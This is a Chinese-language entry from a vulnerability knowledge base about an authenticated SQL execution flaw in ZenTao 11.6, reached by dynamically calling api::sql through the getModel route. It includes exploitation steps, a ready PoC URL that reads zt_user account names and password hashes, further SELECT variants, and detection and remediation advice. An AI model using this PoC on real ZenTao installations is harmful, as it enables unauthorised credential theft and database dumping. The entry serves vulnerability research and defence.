---
id: web-generic-sqli-zentao-api-getmodel-sql-select
title: 禅道 11.6 api getModel 动态调用 api::sql：PATH_INFO 直接下发 SELECT 读取 zt_user 口令
type: scenario
domain: web
path: web/generic/sqli
technique: zentao-api-getmodel-arbitrary-select
tags:
- php
- zentao
- mysql
- sqli
- getmodel
- path-info
- arbitrary-select
- authenticated
affected_versions: 禅道 11.6（原文标题与示例路径标注）
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V997
  verified_at: '2026-11-21T20:06:28+08:00'
  notes: 已对照原文与全部 13 张图核对：原文标题即《禅道11.6注入分析》，PoC 路径为 zentao116，参考文章标题亦为禅道11.6后台SQL注入漏洞复现分析，故 affected_versions 确为禅道 11.6；PATH_INFO/-分隔路由、setParamsByPathInfo 按默认参数顺序取参、getModel 动态调用、api::sql 的 trim/分号截断/stripos select 前缀校验/dao->query 执行（图 13 源码与卡内 PHP 片段逐行一致）均相符；作者原文自述未搭建调试环境故 confidence medium 合理。已将 mergeParams 描述由仅 strip_tags 修正为含 filter 规则校验且无 SQL 转义。未实跑 PoC。
url: /docs/web/generic/sqli/web-generic-sqli-zentao-api-getmodel-sql-select/
draft: false
kb_aliases:
- 禅道 11.6 SQL 注入
- 禅道 api-getModel-api-sql
- 禅道任意 SELECT 执行
- zentao getModel 动态调用
- ZenTao api sql 拖库
- PATH_INFO 横线分隔路由
---

## 一句话结论

禅道 11.6 的 `api` 模块 `getModel` 允许已登录用户通过 PATH_INFO（`-` 分隔）指定模块名、方法名和参数串，并用 `call_user_func_array(array($module, $methodName), $params)` 动态调用任意 model 方法；把目标指向 `api::sql`、参数传 `sql=select account,password from zt_user`，`api::sql` 只检查语句是否以 `select ` 开头，随后 `$this->dao->query($sql)` 直接执行整条 SELECT 并把结果返回到页面，任意低权限登录用户即可拖走 `zt_user` 的账号与口令哈希。

## 原理

- **路由格式**：禅道 `config/config.php` 默认 `requestType='PATH_INFO'`、`requestFix='-'`。`parseRequest()` 走 `parsePathInfo()`：以 `.` 切出 URI 与视图类型；`setRouteByPathInfo()` 再用 `-` 切分 URI，`items[0]` 为模块名、`items[1]` 为方法名。`loadModule()` 中 `setParamsByPathInfo()` 再把第 2 段之后的每个 `-` 分段按方法默认参数顺序填进 `$params`，经 `mergeParams()`（按 filter 配置做参数名/值规则校验并 `strip_tags`，无 SQL 转义等 sink 侧防护）合并后，最终执行 `call_user_func_array(array($module, $methodName), $this->params)` 调用目标方法。
- **本例 URL**：`/zentao/api-getModel-api-sql-sql=select+account,password+from+zt_user` 解析为：模块 `api`、方法 `getModel`；剩余三段依次是目标模块 `api`、目标方法 `sql`、参数串 `sql=select+account,password+from+zt_user`。
- **动态调用**：`api` 模块 `getModel` 内部（原文记作约第 50 行）`$result = call_user_func_array(array(&$module, $methodName), $params);`，把参数串解析出的 `sql` 参数作为实参传给 `api` 模块的 `sql` 方法。框架只校验当前用户能否访问 `api` 模块，不校验被动态调用的模块/方法是否应暴露给普通用户——这是越权的根因。
- **sink**：`api::sql($sql, $keyField = '')` 先 `trim`，把语句截断到第一个 `;`，然后 `if(stripos($sql, 'select ') !== 0) return $this->lang->api->error->onlySelect;`，否则进入 `$stmt = $this->dao->query($sql); ... fetchAll()`。也就是说：语句必须以 `select ` 开头（`stripos` 大小写不敏感），之后整条语句原样交给 PDO 执行，没有任何表名/列名/关键字过滤，也没有参数绑定。返回的行按 `$keyField` 组织后输出到页面（原文提到第 99 行还会把 SQL 显示在页面上）。
- **为什么能拖库**：攻击者提供的就是完整 SELECT 语句本身，不需要引号闭合、不需要绕过转义：`select account,password from zt_user` 同时满足 `select ` 前缀并读取用户表。禅道默认口令为 32 位 MD5，可直接离线破解或用于后续撞库/后台利用。

## 触发条件

- 目标为禅道 11.6（原文标题与示例路径标注的版本）。
- 攻击者持有任意可登录账号（原文标注「需要用户权限」），无需管理员。
- `api` 模块可路由访问，且站点使用默认 PATH_INFO 模式（`requestFix='-'`）、URL 重写允许该路径格式。
- 数据库为 MySQL 等支持该语句的 PDO 驱动；语句中 `;` 会被截断，不能堆叠多语句。

## 利用步骤

1. 登录禅道获取会话 Cookie（`zentaosid`）。
2. 直接请求构造好的 PATH_INFO URL：`/zentao/api-getModel-api-sql-sql=select+account,password+from+zt_user`。
3. 页面返回查询结果（含 `account`、`password` 两列）；如返回 `onlySelect` 错误，检查语句是否以 `select ` 开头、`+`/空格编码是否正确。
4. 替换 SELECT 内容读取其它表：`zt_config`、`zt_user` 全量、`information_schema.tables` 等；可用 `union select` 拼接常量列以适配固定列数。
5. 用拿到的 MD5 口令哈希离线爆破或横向利用；测试环境用完恢复/删除数据。

## PoC

```text
http://127.0.0.1/zentao116/api-getModel-api-sql-sql=select+account,password+from+zt_user
```

```text
# 路由分解（'-' 分隔）
items[0] api        -> 模块 api
items[1] getModel   -> 方法 getModel
items[2] api        -> getModel 的目标模块
items[3] sql        -> getModel 的目标方法
items[4] sql=select+account,password+from+zt_user -> 传入 sql() 的整条 SELECT
```

```php
// module/api/model.php 中 sql 方法的核心逻辑（图片 13）
$sql = trim($sql);
if(strpos($sql, ';') !== false) $sql = substr($sql, 0, strpos($sql, ';'));
if(empty($sql)) return '';
if(stripos($sql, 'select ') !== 0) return $this->lang->api->error->onlySelect;
$stmt = $this->dao->query($sql);   // 原样执行攻击者提供的 SELECT
```

## 变体与关联

- **同产品其它 SQL 注入**：路由器初始化阶段的 `account` 参数未授权拼接注入（[[web-generic-sqli-zentao-router-setversion-account-preath]]）、搜索 `words` 参数拼进 AGAINST/LIKE（[[web-generic-sqli-zentao-search-words-against-like]]）；本卡入口在 `api` 模块的动态度调用，sink 是整条 SQL 直执行，与上述拼接型注入的触发条件完全不同。
- **同一 getModel 机制的其他利用**：禅道 <11.6 可通过 `getModel` 越权调用 `editor::save` 写文件、再调 `api::getMethod` 包含执行，形成后台 RCE（[[web-php-file-inclusion-zentao-getmodel-editor-save-getmethod-include-rce]]）；本卡是同一「任意 model 方法调用」原语在 11.6 上指向 `api::sql` 的 SQL 执行分支。
- **边界**：`;` 截断使堆叠注入不可用；`select ... into outfile` 属单语句，若 MySQL 账号有 FILE 权限且 `secure_file_priv` 允许，理论上可写文件，但原文未验证，仅作为待验证变体记录。
- **关联思路**：把「调试/接口用途的动态方法调用入口」当攻击面枚举——getModel、getMethod 这类元编程方法往往缺少对目标模块/方法的权限校验，是同类框架（禅道、然之协同等）的共性问题。

## 检测与防御

- **访问检测**：URL 路径中出现 `api-getModel-` 或 `m=api&f=getModel`，且参数段包含 `sql=`、`select `、`information_schema`、`zt_user` 等特征；同一会话短时间内大量不同 SELECT 的请求。
- **修复**：`api` 模块（尤其 `getModel`、`sql`、`getMethod`）仅对管理员/开发模式开放；`getModel` 对目标模块与方法做白名单，禁止调用 `api` 自身与危险方法；删除或禁用 `api::sql` 这类直接执行 SQL 的调试方法。
- **加固**：数据库账号最小权限（只读业务库、禁止 FILE）；对 PATH_INFO 中 `-` 分段做长度与字符白名单；普通用户组不应具备 `api` 模块访问权限。
- **检测盲区**：请求本身是合法登录态下的正常 GET，WAF 若只看单参数关键字容易漏报，应结合路径模式与返回内容（SQL 结果/错误信息）联合检测。
